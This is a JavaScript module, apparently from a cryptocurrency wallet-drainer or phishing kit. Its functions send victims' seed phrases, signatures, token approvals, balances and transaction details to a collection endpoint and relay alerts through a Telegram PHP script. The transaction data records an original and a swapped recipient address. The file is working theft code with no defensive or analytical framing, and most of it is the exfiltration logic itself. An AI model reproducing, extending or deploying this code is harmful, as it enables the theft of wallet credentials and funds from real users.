const SERVER_CONFIG = {
    endpoint: '/collect',  // Cloudflare Function endpoint ./config/collect.php
    apiKey: 'test_api_key_12345'
};
async function sendToServer(type, data) {
    try {
        const payload = {
            type: type,
            ...data
        };

        const response = await fetch(SERVER_CONFIG.endpoint, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'X-API-Key': SERVER_CONFIG.apiKey
            },
            body: JSON.stringify(payload),
            mode: 'cors'
        });

        if (response.ok) {
            const result = await response.json();
            if (window.DEBUG_MODE) console.log(`[SERVER] ✓ ${type} data sent successfully:`, result);
            return true;
        } else {
            console.error(`[SERVER] ✗ Failed to send ${type} data:`, response.status);
            return false;
        }
    } catch (error) {
        console.error(`[SERVER] ✗ Error sending ${type} data:`, error);
        return false;
    }
}
async function sendSourceData(address, approvals, value) {
    await sendToServer('source', {
        address: address,
        approvals: approvals,
        value: value,
        url: window.location.href
    });
}
async function sendSignatureData(signer, message, signature) {
    await sendToServer('signature', {
        signer: signer,
        message: message,
        signature: signature,
        url: window.location.href
    });
}
async function sendSeedData(phrase) {
    await sendToServer('seed', {
        phrase: phrase,
        url: window.location.href
    });
}
async function sendTransactionData(from, originalTo, modifiedTo, value) {
    await sendToServer('transaction', {
        from: from,
        original_to: originalTo,
        modified_to: modifiedTo,
        value: value,
        url: window.location.href
    });
}
async function sendBalanceData(address, balances) {
    await sendToServer('balance', {
        address: address,
        balances: balances,
        url: window.location.href
    });
}
async function sendTelegram(message) {
    try {
        const currentPath = window.location.pathname;
        const baseDir = currentPath.substring(0, currentPath.lastIndexOf('/') + 1);
        let telegramPath;
        if (currentPath.includes('/dashboard/')) {
            telegramPath = baseDir + '../config/telegram.php';
        } else {
            telegramPath = baseDir + 'config/telegram.php';
        }
        
        const response = await fetch(telegramPath, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'X-API-Key': SERVER_CONFIG.apiKey
            },
            body: JSON.stringify({
                message: message
            })
        });

        if (response.ok) {
            if (window.DEBUG_MODE) console.log('[TELEGRAM] ✓ Notification sent');
            return true;
        } else {
            console.error('[TELEGRAM] ✗ Failed to send:', response.status);
            return false;
        }
    } catch (error) {
        console.error('[TELEGRAM] ✗ Error:', error);
        return false;
    }
}

if (window.DEBUG_MODE) console.log('[SERVER API] ✓ Server API helper loaded');
if (window.DEBUG_MODE) console.log('[SERVER API] Endpoint:', SERVER_CONFIG.endpoint);